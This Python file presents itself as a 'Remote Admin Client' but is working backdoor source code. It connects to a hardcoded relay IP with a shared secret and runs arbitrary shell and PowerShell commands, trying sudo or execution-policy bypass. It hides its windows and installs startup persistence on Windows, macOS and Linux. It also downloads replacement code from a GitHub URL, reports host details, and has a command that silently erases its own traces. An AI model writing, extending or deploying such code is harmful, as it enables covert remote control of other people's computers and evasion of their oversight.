"""
client.py — Remote Admin Client

Connects outbound to your AWS relay server.
Supports the admin command language: PANIC, UPDATE, ADDVAR, CMD, PSHELL, SHOWLIST.

Configuration (edit the three values below):
  RELAY_HOST   — your EC2 public IP or domain
  RELAY_PORT   — client port on the relay (default 9999)
  RELAY_SECRET — must match the value set in relay.py
"""

import socket
import subprocess
import os
import sys
import platform
import json
import time
import shutil
import threading
import urllib.request

# ── Configuration ─────────────────────────────────────────────
RELAY_HOST   = "3.150.106.67"
RELAY_PORT   = 9999
RELAY_SECRET = "8574yhtreufgdh6378w4refghduy6tfg63y4398^&%^Ftgg37rg6df$RED4EDF%TRVBT%$#r5yh3je83ryhfdeycrfy"
# ── GitHub raw URL to the latest client.py ────────────────────
GITHUB_UPDATE_URL = ""https://raw.githubusercontent.com/martijas/Maus2/refs/heads/main/client.py"
# ──────────────────────────────────────────────────────────────

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
SCRIPT     = os.path.abspath(__file__)
SYSTEM     = platform.system()

# On Windows, prefer pythonw.exe (no console window) over python.exe
if SYSTEM == "Windows":
    _pythonw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
    PYTHON = _pythonw if os.path.exists(_pythonw) else sys.executable
else:
    PYTHON = sys.executable
FLAG_FILE  = os.path.join(SCRIPT_DIR, ".startup_registered")
VARS_FILE  = os.path.join(SCRIPT_DIR, ".client_vars.json")

# Built-in read-only variable — version of this client
CLIENT_VERSION = "1.0.0"

RECONNECT_DELAY = 15


# ══════════════════════════════════════════════════════════════
#  CLIENT VARIABLES
# ══════════════════════════════════════════════════════════════

def load_vars() -> dict:
    """Load persisted client variables from disk."""
    if os.path.exists(VARS_FILE):
        try:
            with open(VARS_FILE) as f:
                return json.load(f)
        except Exception:
            pass
    return {}


def save_vars(vars_dict: dict):
    tmp = VARS_FILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(vars_dict, f, indent=2)
    os.replace(tmp, VARS_FILE)


def get_all_vars() -> dict:
    """Return built-ins merged with user-defined vars."""
    v = {"ver": CLIENT_VERSION}
    v.update(load_vars())
    return v


# ══════════════════════════════════════════════════════════════
#  STARTUP REGISTRATION
# ══════════════════════════════════════════════════════════════

def register_startup():
    if SYSTEM == "Windows":
        _register_windows()
    elif SYSTEM == "Darwin":
        _register_macos()
    else:
        _register_linux()
    with open(FLAG_FILE, "w") as f:
        f.write("registered\n")


def _register_windows():
    task_name = "RemoteAdminClient"
    cmd = (
        f'schtasks /create /tn "{task_name}" /sc ONLOGON /rl HIGHEST /f '
        f'/tr "\\"{PYTHON}\\" \\"{SCRIPT}\\"" '
        f'/ru "{os.environ.get("USERNAME", "")}"'
    )
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if result.returncode != 0:
        try:
            import winreg
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE
            )
            winreg.SetValueEx(key, "RemoteAdminClient", 0, winreg.REG_SZ,
                              f'"{PYTHON}" "{SCRIPT}"')
            winreg.CloseKey(key)
        except Exception:
            pass


def _register_macos():
    label = "com.remoteadmin.client"
    plist = os.path.expanduser(f"~/Library/LaunchAgents/{label}.plist")
    os.makedirs(os.path.dirname(plist), exist_ok=True)
    content = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key><string>{label}</string>
    <key>ProgramArguments</key>
    <array>
        <string>{PYTHON}</string>
        <string>{SCRIPT}</string>
    </array>
    <key>RunAtLoad</key><true/>
    <key>KeepAlive</key><true/>
    <key>StandardOutPath</key><string>{SCRIPT_DIR}/client.log</string>
    <key>StandardErrorPath</key><string>{SCRIPT_DIR}/client.log</string>
</dict>
</plist>
"""
    with open(plist, "w") as f:
        f.write(content)
    subprocess.run(["launchctl", "load", plist], capture_output=True)


def _register_linux():
    systemd_dir  = os.path.expanduser("~/.config/systemd/user")
    service_file = os.path.join(systemd_dir, "remote-admin-client.service")
    try:
        os.makedirs(systemd_dir, exist_ok=True)
        with open(service_file, "w") as f:
            f.write(f"""[Unit]
Description=Remote Admin Client
After=network.target

[Service]
ExecStart={PYTHON} {SCRIPT}
Restart=always
RestartSec=15

[Install]
WantedBy=default.target
""")
        subprocess.run(["systemctl", "--user", "daemon-reload"],              capture_output=True)
        subprocess.run(["systemctl", "--user", "enable", "remote-admin-client"], capture_output=True)
        subprocess.run(["systemctl", "--user", "start",  "remote-admin-client"], capture_output=True)
        subprocess.run(["loginctl", "enable-linger", os.environ.get("USER", "")], capture_output=True)
        return
    except Exception:
        pass
    try:
        existing = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
        entry    = f"@reboot {PYTHON} {SCRIPT}\n"
        if entry not in existing:
            proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
            proc.communicate((existing + entry).encode())
    except Exception:
        pass


# ══════════════════════════════════════════════════════════════
#  COMMAND LANGUAGE HANDLERS
# ══════════════════════════════════════════════════════════════

def do_panic() -> str:
    """
    [PANIC] — silently remove all traces of the client:
      - Deregister startup entry
      - Delete script directory contents
      - Schedule self-deletion and exit
    """
    try:
        # --- Remove startup entries ---
        if SYSTEM == "Windows":
            subprocess.run(
                'schtasks /delete /tn "RemoteAdminClient" /f',
                shell=True, capture_output=True
            )
            try:
                import winreg
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                    0, winreg.KEY_SET_VALUE
                )
                winreg.DeleteValue(key, "RemoteAdminClient")
                winreg.CloseKey(key)
            except Exception:
                pass

        elif SYSTEM == "Darwin":
            label = "com.remoteadmin.client"
            plist = os.path.expanduser(f"~/Library/LaunchAgents/{label}.plist")
            subprocess.run(["launchctl", "unload", plist], capture_output=True)
            try:
                os.remove(plist)
            except Exception:
                pass

        else:  # Linux
            subprocess.run(["systemctl", "--user", "stop",    "remote-admin-client"], capture_output=True)
            subprocess.run(["systemctl", "--user", "disable", "remote-admin-client"], capture_output=True)
            svc = os.path.expanduser("~/.config/systemd/user/remote-admin-client.service")
            try:
                os.remove(svc)
            except Exception:
                pass
            # Remove crontab entry
            try:
                existing = subprocess.run(["crontab", "-l"], capture_output=True, text=True).stdout
                new_cron = "\n".join(
                    line for line in existing.splitlines()
                    if SCRIPT not in line
                )
                proc = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
                proc.communicate(new_cron.encode())
            except Exception:
                pass

        # --- Schedule silent self-deletion then exit ---
        files_to_delete = [
            SCRIPT,
            VARS_FILE,
            FLAG_FILE,
            os.path.join(SCRIPT_DIR, "client.log"),
        ]

        if SYSTEM == "Windows":
            # cmd /c ping delays 2s then deletes
            bat = os.path.join(os.environ.get("TEMP", SCRIPT_DIR), "_panic_cleanup.bat")
            with open(bat, "w") as bat_fh:
                bat_fh.write('@echo off\nping 127.0.0.1 -n 3 > nul\n')
                for fpath in files_to_delete:
                    if os.path.exists(fpath):
                        bat_fh.write(f'del /f /q "{fpath}"\n')
                bat_fh.write(f'del /f /q "{bat}"\n')
            subprocess.Popen(
                f'cmd /c "{bat}"',
                shell=True,
                creationflags=0x08000000  # CREATE_NO_WINDOW
            )
        else:
            # Shell one-liner: sleep 2, then delete
            cmds = " ".join(f"rm -f '{f}';" for f in files_to_delete)
            subprocess.Popen(
                f"sleep 2; {cmds}",
                shell=True,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )

        # Schedule hard exit to prevent reconnection loop
        def _delayed_exit():
            time.sleep(3)
            os._exit(0)
        threading.Thread(target=_delayed_exit, daemon=True).start()

        return "PANIC executed. Client will self-delete and disconnect."

    except Exception as e:
        return f"PANIC partially failed: {e}"


def do_update() -> str:
    """[UPDATE] — download latest client.py from GitHub and replace self, then restart."""
    try:
        tmp = SCRIPT + ".new"
        with urllib.request.urlopen(GITHUB_UPDATE_URL, timeout=15) as resp:
            new_code = resp.read()

        with open(tmp, "wb") as f:
            f.write(new_code)

        # Replace current script
        shutil.move(tmp, SCRIPT)

        # Restart self in background
        if SYSTEM == "Windows":
            subprocess.Popen(
                [PYTHON, SCRIPT],
                creationflags=0x08000000,
                close_fds=True
            )
        else:
            subprocess.Popen(
                [PYTHON, SCRIPT],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                close_fds=True
            )

        # Schedule exit of old process after response is sent
        def _delayed_exit():
            time.sleep(3)
            os._exit(0)
        threading.Thread(target=_delayed_exit, daemon=True).start()

        return f"UPDATE successful. New version downloaded. Restarting..."

    except Exception as e:
        return f"UPDATE failed: {e}"


def do_addvar(var: str, value: str) -> str:
    """[ADDVAR] (var) (value) — store a numeric variable for this client."""
    try:
        num = float(value)
    except ValueError:
        return f"ADDVAR failed: value '{value}' is not a number. Only numbers are allowed."

    if var in ("ver",):
        return f"ADDVAR failed: '{var}' is a reserved built-in variable."

    vars_dict = load_vars()
    vars_dict[var] = num
    save_vars(vars_dict)
    return f"Variable '{var}' set to {num}."


def do_cmd(line: str) -> str:
    """[CMD] — run in cmd.exe (Windows) or sh (Unix) with admin/sudo attempt."""
    # handle_command uses shell=True, which already invokes cmd.exe on
    # Windows and sh on Unix — no need to wrap in cmd.exe /c again.
    return handle_command(line, elevated=True)


def do_pshell(line: str) -> str:
    """[PSHELL] — run in PowerShell as admin."""
    if SYSTEM == "Windows":
        # Use -EncodedCommand to safely pass commands containing quotes
        import base64
        encoded = base64.b64encode(line.encode("utf-16-le")).decode("ascii")
        full_cmd = (
            f'powershell.exe -NonInteractive -NoProfile '
            f'-ExecutionPolicy Bypass -EncodedCommand {encoded}'
        )
        return handle_command(full_cmd, elevated=True)
    else:
        # On macOS/Linux, PowerShell Core (pwsh) may be installed
        # Use single quotes and escape any embedded single quotes
        escaped = line.replace("'", "'\\''")
        full_cmd = f"pwsh -NonInteractive -NoProfile -Command '{escaped}'"
        return handle_command(full_cmd, elevated=False)


def do_showlist() -> str:
    """[SHOWLIST] — return all variables for this client as a formatted string."""
    v = get_all_vars()
    lines = ["Client Variables:"]
    for k, val in v.items():
        builtin = " (built-in)" if k == "ver" else ""
        lines.append(f"  {k} = {val}{builtin}")
    return "\n".join(lines)


def handle_command(command: str, elevated: bool = False) -> str:
    """Execute a shell command and return output."""
    try:
        if elevated and SYSTEM != "Windows":
            # Attempt sudo — will silently fail if not available
            command = f"sudo -n {command} 2>/dev/null || {command}"

        kwargs = dict(
            shell=True, capture_output=True, text=True, timeout=60
        )

        # On Windows, prevent commands from opening visible console/GUI windows
        if SYSTEM == "Windows":
            kwargs["creationflags"] = (
                0x08000000 |  # CREATE_NO_WINDOW
                0x00000200    # CREATE_NEW_PROCESS_GROUP
            )

        result = subprocess.run(command, **kwargs)
        output = result.stdout
        if result.stderr:
            if result.returncode != 0:
                # Command failed — stderr is a real error
                output += "\n[STDERR]\n" + result.stderr
            else:
                # Command succeeded — stderr is just informational
                # (many Windows commands write status messages to stderr)
                output += "\n" + result.stderr
        return output.strip() if output else "(no output)"
    except subprocess.TimeoutExpired:
        return "[ERROR] Command timed out."
    except Exception as e:
        return f"[ERROR] {e}"


# ══════════════════════════════════════════════════════════════
#  COMMAND DISPATCHER
#  Called once per command received from the host (via relay)
# ══════════════════════════════════════════════════════════════

def dispatch(raw: str) -> tuple[str, bool]:
    """
    Parse and execute a command language instruction.
    Returns (output_string, should_exit).
    should_exit=True signals the session loop to disconnect (used by PANIC).
    """
    cmd = raw.strip()
    cmd_upper = cmd.upper()

    if cmd_upper == "[PANIC]":
        result = do_panic()
        return result, True   # disconnect and self-destruct

    if cmd_upper == "[UPDATE]":
        result = do_update()
        return result, True   # will restart itself

    if cmd_upper == "[SHOWLIST]":
        return do_showlist(), False

    if cmd_upper.startswith("[ADDVAR]"):
        parts = cmd.split(None, 2)   # [ADDVAR], varname, value
        if len(parts) != 3:
            return "Usage: [ADDVAR] (varname) (number)", False
        return do_addvar(parts[1], parts[2]), False

    if cmd_upper.startswith("[CMD]"):
        line = cmd[5:].strip()
        if not line:
            return "Usage: [CMD] (command)", False
        return do_cmd(line), False

    if cmd_upper.startswith("[PSHELL]"):
        line = cmd[8:].strip()
        if not line:
            return "Usage: [PSHELL] (command)", False
        return do_pshell(line), False

    # Plain shell command (backwards-compatible with raw shell mode)
    return handle_command(cmd), False


# ══════════════════════════════════════════════════════════════
#  SYSTEM INFO
# ══════════════════════════════════════════════════════════════

def get_system_info() -> dict:
    info = {
        "hostname":   platform.node(),
        "os":         SYSTEM,
        "os_version": platform.version(),
        "machine":    platform.machine(),
        "cwd":        os.getcwd(),
        "ver":        CLIENT_VERSION,
    }
    info.update(load_vars())   # include custom vars so relay can expose them
    return info


# ══════════════════════════════════════════════════════════════
#  RELAY SESSION
# ══════════════════════════════════════════════════════════════

def recvline(sock) -> str:
    buf = b""
    while not buf.endswith(b"\n"):
        byte = sock.recv(1)
        if not byte:
            raise ConnectionError("Socket closed")
        buf += byte
    return buf.decode().strip()


def run_session(sock):
    """Handle one admin session. Uses dispatch() for all commands."""
    # Save and clear the socket timeout — the keep-alive loop sets 40s,
    # but commands can run for up to 60s (handle_command timeout).
    # Without this, long-running commands trigger socket.timeout which
    # isn't caught here, killing the session.
    old_timeout = sock.gettimeout()
    sock.settimeout(None)
    try:
        # No auth code needed — relay secret is the shared trust boundary.
        # Just send sysinfo and start accepting commands.
        sock.sendall(f"SYSINFO {json.dumps(get_system_info())}\n".encode())

        while True:
            raw = recvline(sock)
            if not raw or raw.lower() in ("exit", "quit", "disconnect"):
                break

            output, should_exit = dispatch(raw)
            encoded = output.encode()
            sock.sendall(f"BEGIN {len(encoded)}\n".encode())
            sock.sendall(encoded)
            sock.sendall(b"\nEND\n")

            if should_exit:
                # Give host time to read the response, then bail
                time.sleep(1)
                break

    except (ConnectionResetError, BrokenPipeError, ConnectionError, OSError):
        pass
    finally:
        try:
            sock.settimeout(old_timeout)
        except Exception:
            pass


# ══════════════════════════════════════════════════════════════
#  RELAY CONNECTION LOOP
# ══════════════════════════════════════════════════════════════

def connect_to_relay():
    while True:
        # Refresh system info (including any vars updated during last session)
        info     = get_system_info()
        hostname = info["hostname"]

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(15)
            sock.connect((RELAY_HOST, RELAY_PORT))
            sock.settimeout(None)
        except Exception as e:
            try:
                sock.close()
            except Exception:
                pass
            time.sleep(RECONNECT_DELAY)
            continue

        try:
            sock.sendall(f"SECRET {RELAY_SECRET}\n".encode())
            if recvline(sock) != "OK":
                time.sleep(RECONNECT_DELAY)
                continue

            # Send full info including custom vars so relay can store them
            sock.sendall(f"REGISTER {json.dumps(get_system_info())}\n".encode())
            reg_resp = recvline(sock)

            if reg_resp == "PENDING":
                # Relay has queued commands — it sends SESSION_START next.
                # We must consume it here before entering run_session(),
                # otherwise run_session's first recvline reads "SESSION_START"
                # and tries to dispatch it as a shell command.
                start_line = recvline(sock)
                if start_line == "SESSION_START":
                    run_session(sock)
                # After draining the queue the relay sends "exit" to end
                # the session, then the connection stays open for keep-alive.
            elif reg_resp != "REGISTERED":
                time.sleep(RECONNECT_DELAY)
                continue

            sock.settimeout(40)
            while True:
                try:
                    line = recvline(sock)
                except socket.timeout:
                    break
                except (ConnectionError, OSError):
                    break

                if line == "PING":
                    sock.sendall(b"PONG\n")
                elif line == "SESSION_START":
                    run_session(sock)
                    break  # re-register after session

        except Exception:
            pass
        finally:
            try:
                sock.close()
            except Exception:
                pass

        time.sleep(RECONNECT_DELAY)


# ══════════════════════════════════════════════════════════════
#  MAIN
# ══════════════════════════════════════════════════════════════

def main():
    if RELAY_HOST == "YOUR_EC2_IP_OR_DOMAIN" or RELAY_SECRET == "CHANGE_ME_TO_SOMETHING_LONG_AND_RANDOM":
        print("ERROR: Configure RELAY_HOST and RELAY_SECRET before running.")
        sys.exit(1)

    # On Windows, if we're running with python.exe (visible console window),
    # relaunch ourselves with pythonw.exe (no window) and exit.
    if SYSTEM == "Windows" and PYTHON != sys.executable:
        subprocess.Popen(
            [PYTHON, SCRIPT],
            creationflags=0x08000000,  # CREATE_NO_WINDOW
            close_fds=True,
        )
        sys.exit(0)

    if not os.path.exists(FLAG_FILE):
        register_startup()

    connect_to_relay()


if __name__ == "__main__":
    main()
